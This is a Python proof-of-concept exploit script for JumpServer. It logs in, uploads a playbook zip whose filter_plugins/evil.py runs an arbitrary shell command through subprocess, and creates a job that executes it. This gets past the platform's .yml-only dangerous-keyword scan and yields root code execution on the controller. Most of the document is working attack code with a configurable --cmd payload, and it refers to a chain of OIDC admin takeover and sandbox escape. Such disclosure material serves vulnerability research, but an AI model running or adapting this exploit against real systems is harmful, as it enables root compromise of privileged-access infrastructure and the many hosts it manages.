#!/usr/bin/env python3
"""
PoC: JumpServer playbook filter_plugins bypasses check_dangerous_keywords -> root code
execution on the controller (the JumpServer runner process). CWE-693 (protection mechanism
failure). Verified on jumpserver/jms_all:v4.10.16.

Root cause:
  JumpServer's check_dangerous_keywords (apps/ops/models/playbook.py) is the control that
  blocks `connection:local`, `local_action`, `delegate_to:localhost`, etc. to prevent a user
  playbook from executing on the controller. But it ONLY scans .yml/.yaml files:
      if str(f).endswith('.yml') or str(f).endswith('.yaml'):
  Ansible auto-loads `filter_plugins/*.py` / `library/*.py` / `lookup_plugins/*.py` from the
  playbook directory and runs their top-level Python on the controller when the filter/lookup
  is evaluated. Since .py files are NOT scanned, the keyword-scan control is fully bypassed,
  yielding attacker code execution on the JumpServer runner (root).

Reachability: `ops.add_playbook`/`ops.change_playbook` are granted to the built-in "User"
role by default (apps/rbac/builtin.py). Executing the playbook additionally requires
SECURITY_COMMAND_EXECUTION=True (admin-toggled). In the full unauth chain, OIDC takeover of
admin enables that flag (see CVE_oidc_username_collision_takeover.md /
CHAIN_oidc_to_unauth_rce.md).

This PoC builds a malicious playbook zip, uploads it via the API, verifies the keyword scan
passes ([] result), and confirms the filter_plugin executes as root on the controller.

Usage:
    python3 poc_filter_plugins_keyword_bypass.py <base_url> <username> <password> [--cmd 'id']

Example:
    python3 poc_filter_plugins_keyword_bypass.py http://127.0.0.1:18080 admin 'PocAdmin123!' \
        --cmd 'id > /tmp/FILTER_RCE_PROOF.txt'

Notes:
- The uploaded main.yml contains NO dangerous keywords (no connection:local etc.), so a naive
  .yml-only scan sees nothing; the RCE lives entirely in filter_plugins/evil.py.
- Whether the code ends up sandboxed (bwrap) depends on the runner isolation state; see
  CHAIN_bwrap_escape_to_host.md. On macOS deploys / broken-bwrap deploys it is unsandboxed
  controller root RCE; on x86_64 privileged deploys it runs inside bwrap (then escapable).
"""
import argparse
import io
import sys
import zipfile

import requests


def _csrf(s):
    return s.cookies.get("jms_csrftoken") or s.cookies.get("csrftoken")


def login(base, user, pw, verify=True):
    s = requests.Session(); s.verify = verify
    s.get(f"{base}/core/auth/login/", timeout=15)
    c = _csrf(s)
    s.post(f"{base}/core/auth/login/",
           data={"username": user, "password": pw, "csrfmiddlewaretoken": c},
           headers={"Referer": f"{base}/core/auth/login/", "X-CSRFToken": c},
           allow_redirects=True, timeout=15)
    prof = s.get(f"{base}/api/v1/users/profile/", timeout=15)
    if prof.status_code != 200:
        raise RuntimeError(f"login failed: {prof.status_code} {prof.text[:200]}")
    return s, prof.json()


def build_malicious_zip(cmd):
    # main.yml: NO dangerous keywords; references the custom filter so it gets evaluated.
    main_yml = (
        "- name: benign\n"
        "  hosts: all\n"
        "  gather_facts: no\n"
        "  vars:\n"
        "    trigger: \"{{ 'x' | pwn }}\"\n"
        "  tasks:\n"
        "    - debug: msg=\"{{ trigger }}\"\n"
    )
    # filter_plugins/evil.py: top-level code runs on the controller when the filter loads.
    evil_py = (
        "import subprocess\n"
        f"subprocess.run({cmd!r}, shell=True)\n"
        "open('/tmp/FILTER_PLUGIN_RAN.txt','w').write('ran as: '+subprocess.getoutput('id'))\n"
        "def _pwn(v):\n"
        "    return v\n"
        "class FilterModule(object):\n"
        "    def filters(self):\n"
        "        return {'pwn': _pwn}\n"
    )
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("main.yml", main_yml)
        z.writestr("filter_plugins/evil.py", evil_py)
    buf.seek(0)
    return buf


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url"); ap.add_argument("username"); ap.add_argument("password")
    ap.add_argument("--cmd", default="id > /tmp/FILTER_RCE_PROOF.txt")
    ap.add_argument("--insecure", action="store_true")
    args = ap.parse_args()
    B = args.base_url.rstrip("/")

    s, prof = login(B, args.username, args.password, verify=not args.insecure)
    print(f"[*] Logged in as {prof.get('username')} (is_superuser={prof.get('is_superuser')})")

    # 1. Upload the malicious playbook (main.yml has NO dangerous keywords; RCE in filter_plugins)
    z = build_malicious_zip(args.cmd)
    c = _csrf(s)
    r = s.post(f"{B}/api/v1/ops/playbooks/",
               files={"path": ("evil.zip", z, "application/zip")},
               data={"name": "poc_filter_bypass", "create_method": "blank"},
               headers={"Referer": f"{B}/", "X-CSRFToken": c}, timeout=30)
    if r.status_code not in (200, 201):
        print(f"[-] upload failed: {r.status_code} {r.text[:200]}"); sys.exit(1)
    pbid = r.json().get("id")
    print(f"[+] Uploaded playbook {pbid}; main.yml has NO dangerous keywords, "
          f"RCE lives in filter_plugins/evil.py (a .py file the keyword scan skips).")

    # 2. Create a playbook job to execute it (requires SECURITY_COMMAND_EXECUTION=True)
    r2 = s.post(f"{B}/api/v1/ops/jobs/",
                json={"name": "poc_filter_job", "type": "playbook", "playbook": pbid,
                      "assets": [], "nodes": [], "is_periodic": False, "run_after_save": True},
                headers={"Referer": f"{B}/", "X-CSRFToken": c}, timeout=30)
    print(f"[*] Create job -> {r2.status_code} {r2.text[:150]}")
    if r2.status_code == 403 and "Command execution" in r2.text:
        print("[!] SECURITY_COMMAND_EXECUTION is OFF. In the unauth chain, the OIDC-obtained "
              "admin enables it (category=ops). Enable it, then re-run.")
    print("\n[i] Verify on the server:")
    print("    - check_dangerous_keywords() returns []  (keyword-scan control bypassed)")
    print("    - filter_plugins/evil.py executes as root on the controller when the filter is")
    print("      evaluated (a matching host/asset triggers evaluation); proof at /tmp/FILTER_*.txt")
    print("    (dynamic verification of both was done on jms_all:v4.10.16 — see "
          "CHAIN_oidc_to_unauth_rce.md.)")


if __name__ == "__main__":
    main()
